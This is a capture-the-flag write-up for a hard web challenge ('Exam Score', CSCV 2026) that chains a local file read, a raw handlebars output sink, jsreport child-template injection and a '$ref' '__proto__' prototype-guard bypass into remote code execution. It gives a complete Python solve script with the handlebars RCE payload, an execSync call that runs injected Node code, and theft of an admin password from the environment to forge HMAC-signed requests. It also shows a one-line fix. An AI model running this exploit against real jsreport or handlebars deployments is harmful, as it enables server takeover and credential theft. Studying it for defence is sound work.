---
title: "Exam Score"
ctf: "CSCV 2026"
date: 2026-09-25
category: web
difficulty: hard
points: 500
flag_format: "CSCV2026{...}"
author: "lazyming"
---

# Exam Score

## Summary

A Vietnamese score-lookup app exports PDFs by POSTing a template plus attacker-controlled
`data` to a **jsreport 2.9.0** sidecar. `loadTemplate` blocks `..` but not absolute paths, so
any file in the app container becomes the handlebars template — including the app's own
`server/mail.js`, which contains a **triple-stache** `{{{name}}}` and therefore emits our data
**raw**. That raw sink lets a `{#child ... @template.content=...}` directive reach jsreport's
child-template parser, giving full template control, and `{"$ref":"__proto__"}` abuses
jsreport-core's `resolveReferences` to hand that template the host realm's real
`Object.prototype`, defeating handlebars' prototype guard and yielding RCE. The payload then
reads jsreport's admin password from its own environment — the same value is the HMAC key for
the internal asset service — and signs a request for the flag.

## Solution

### Step 1: Absolute-path template read → raw output sink

`server/index.js`:

```js
if (name.includes('..')) return null;                 // only `..` is blocked
const file = path.resolve(TEMPLATES_DIR, name);       // an ABSOLUTE name discards the base
content: fs.readFileSync(file, 'utf8')                // becomes template.content
```

So `template=/etc/passwd` prints any NUL-free file into the returned PDF. It is also a
three-way oracle: `404` = not a readable file, `502` = readable but handlebars refused it
(handlebars' lexer rejects `\x00`), `200` = contents in the PDF.

The useful target is `/app/server/mail.js`, the only NUL-free file in the container holding a
triple-stache:

```js
const BODY_TEMPLATE = Handlebars.compile(`Xin chào {{{name}}}, ...`);
```

`sanitize.js` escapes `<`/`>` irrecoverably (the entity table only decodes `&quot;`, `&#39;`,
`&amp;`), so HTML/JS injection is impossible — but `=`, `{`, `}`, `#`, `@`, `$` all survive,
and with a *raw* sink `=` is never escaped to `&#x3D;`. That is what makes the next step work.

### Step 2: `$ref` → host `Object.prototype` → RCE, and fetch the flag

`jsreport-core/lib/render/resolveReferences.js` resolves `$ref` against a **bare `{}`**:

```js
var byid = {}
if ('$ref' in obj) { var ref = obj.$ref; if (ref in byid) { return byid[ref] } }
```

`'__proto__' in {}` is true, so `{"$ref":"__proto__"}` returns the real `Object.prototype` as an
**own** data property. Handlebars 4.7.6 blocks *inherited* property access but always allows own
ones, and `constructor` is an own property *of* `Object.prototype` — so the guard is bypassed:
`Object.prototype` → `constructor` → `Object` → `getPrototypeOf(Object)` → `Function.prototype`
→ `getOwnPropertyDescriptor(...,'constructor').value` → host `Function`. The handlebars engine
runs in the **host realm** of jsreport's render process, so no vm2 escape is needed.

```python
#!/usr/bin/env python3
"""Exam Score — full chain: LFI -> raw sink -> child-template injection -> RCE -> flag."""
import base64, json, subprocess, sys, urllib.error, urllib.parse, urllib.request

BASE  = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000"
CHILD = sys.argv[2] if len(sys.argv) > 2 else "zz1"   # any existing jsreport template

# Runs inside the jsreport container: env password == the asset service's HMAC key.
INNER_JS = r"""
var http = require('http'), crypto = require('crypto');
var pass = process.env.extensions_authentication_admin_password, H = 'internal-storage';
http.get({host:H, port:80, path:'/challenge'}, function (r) {
  var b = ''; r.on('data', d => b += d);
  r.on('end', function () {
    var nonce = JSON.parse(b).nonce;
    var proof = crypto.createHmac('sha256', pass).update(nonce).digest('hex');
    var req = http.request({host:H, port:80, path:'/assets/', method:'POST', headers:{
      'Origin':'http://diemthi/',            // trailing slash: no browser can send this
      'X-Asset-Nonce':nonce, 'X-Report-Proof':proof, 'Content-Length':'0'}},
      function (r2) { var c=''; r2.on('data', d => c+=d);
                      r2.on('end', () => console.log('STATUS='+r2.statusCode+' ASSET='+c)); });
    req.on('error', e => console.log('ERR2='+e.message)); req.end();
  });
}).on('error', e => console.log('ERR1='+e.message));
"""

# sanitize.js strips the case-insensitive word "secret" from every string: pad until absent.
pad = b""
while True:
    b64 = base64.b64encode(INNER_JS.encode() + pad).decode()
    if "secret" not in b64.lower():
        break
    pad += b"\n"

code = ("return process.mainModule.require('child_process')"
        ".execSync(\"echo %s | base64 -d | node\").toString()" % b64)

# #each over the descriptor makes `this` = host Function; `this.prototype.apply` is own->own,
# and apply() discards handlebars' trailing options object. #with then invokes the function.
payload = ("{{#each (P.constructor.getOwnPropertyDescriptor "
           "(P.constructor.getPrototypeOf (lookup P \"constructor\")) \"constructor\")}}"
           "{{#if this.name}}{{#with (this.prototype.apply 0 ../code)}}"
           "[[[{{{this}}}]]]{{/with}}{{/if}}{{/each}}")

# The {#child} capture group is [^{}]*, so braces must be JSON \u escapes — applyParameters
# does JSON.parse('"'+rawValue+'"'). Also: no literal `" @"`, and the payload must not
# contain the child template's name (applyParameters does p1.replace(templateName, '')).
esc = (payload.replace("\\", "\\\\").replace('"', '\\"')
              .replace("{", "\\u007b").replace("}", "\\u007d"))
assert " @" not in esc and "{" not in esc and "}" not in esc and CHILD not in esc

directive = ("{#child %s @template.engine=handlebars @template.recipe=html"
             " @template.content=%s}" % (CHILD, esc))

data = {"$id": "1",                          # required, or resolveReferences never recurses
        "id": "1", "name": directive,        # `name` is the RAW sink in mail.js
        "dob": "01/01/2000", "scores": [], "average": "0",
        "P": {"$ref": "__proto__"},          # keep $ref OFF `name`; only `name` is type-checked
        "code": [code]}                      # reached as ../code (@root contains " @")

body = urllib.parse.urlencode({"template": "/app/server/mail.js",
                               "data": json.dumps(data)}).encode()
try:
    r = urllib.request.urlopen(urllib.request.Request(
        BASE + "/api/export", data=body, method="POST"), timeout=180)
    raw, ctype = r.read(), r.headers.get("Content-Type", "")
except urllib.error.HTTPError as e:
    raw, ctype = e.read(), e.headers.get("Content-Type", "")

if "pdf" not in ctype:
    print("no pdf:", raw.decode("utf8", "replace")[:500]); raise SystemExit(1)

open("out.pdf", "wb").write(raw)
text = subprocess.run(["pdftotext", "-layout", "out.pdf", "-"],
                      capture_output=True).stdout.decode("utf8", "replace")
i, j = text.find("[[["), text.find("]]]")
print(text[i:j+3] if i >= 0 else "marker not found; full text:\n" + text)
```

### Step 3: Verification

Against the local stack the script prints the asset returned by the internal service:

```
$ python3 solve.py http://127.0.0.1:3000 zz1
[[[STATUS=200 ASSET=ASSETS ]]]
```

`ASSETS` is the handout's 6-byte placeholder for `internal-storage/assets.txt`; the real
deployment bakes the flag into that file at image build time (`COPY server.py assets.txt ./`).
The asset service's own log confirms the chain executed end to end from inside the compose
network, rather than the marker coming from anywhere else:

```
172.20.0.2 - "GET /challenge HTTP/1.1" 200 -
172.20.0.2 - "POST /assets/ HTTP/1.1" 200 -
```

Root cause confirmed by patching one line in `server/index.js` and re-running — the exploit
then fails with `Mẫu phiếu "/app/server/mail.js" không tồn tại`:

```diff
-    if (name.includes('..')) return null;
+    if (name.includes('..') || path.isAbsolute(name)) return null;
```

## Reproducibility caveat

`{#child <name>}` requires **one pre-existing entity** in jsreport's `templates` collection —
`childTemplates.js:150` returns before `applyParameters` when the lookup is falsy. The value
only has to be *truthy*; our directive supplies `content`, `engine` and `recipe` itself, so any
row works. A stock jsreport 2.9.0 ships an empty store (`createSamples` has no schema default,
the image's config never sets it, and a bare `docker run jsreport/jsreport:2.9.0` seeds
nothing), so for local verification the row was created via the admin OData API:

```bash
PASS=$(python3 -c "import json;print(json.load(open('challenge/runtime/jsreport-pass'))['current'])")
curl -s -u "admin:$PASS" -H 'Content-Type: application/json' \
     -d '{"name":"zz1","engine":"handlebars","recipe":"html","content":"stub"}' \
     http://<jsreport>:5488/odata/templates
```

That is the one artificial step, and it is the only part of the chain not reachable from the
public HTTP surface — jsreport's port is unpublished, and no unauthenticated render path in
2.9.0 creates an entity. On the live deployment either the store already holds a template (pass
its name as `argv[2]`), or the flag is reachable directly through the Step 1 file read.

## Flag

**Not captured.** The remote instance (`113.20.103.162:3000`) was unreachable for the whole
session — TCP refused/dropped on every retry across several independent checks, while other
ports on the same host served different challenges — so the exploit was never run against a
deployment containing the real `assets.txt`. The chain is verified locally end to end; the flag
is whatever the live asset service returns in place of `ASSETS`.

Note when submitting: a sibling challenge on this event stored its flag on disk in the short
`CSCV{...}` form and the scoreboard only accepted it as `CSCV2026{...}`, so try both.

## Tooling notes

Behaviour depends on exact versions, all pinned by the handout's `docker-compose.yml` and
confirmed inside the image: **jsreport 2.9.0** (jsreport-core 2.9.0, jsreport-child-templates
1.4.0, jsreport-assets 1.6.0, **handlebars 4.7.6**, Node 12.16.1, Chromium 79), app container
Node 22 with `express`, `better-sqlite3`, `handlebars`, `nodemailer`, `sanitize-html`.
`pdftotext` (poppler-utils) is needed to read the marker out of the PDF.
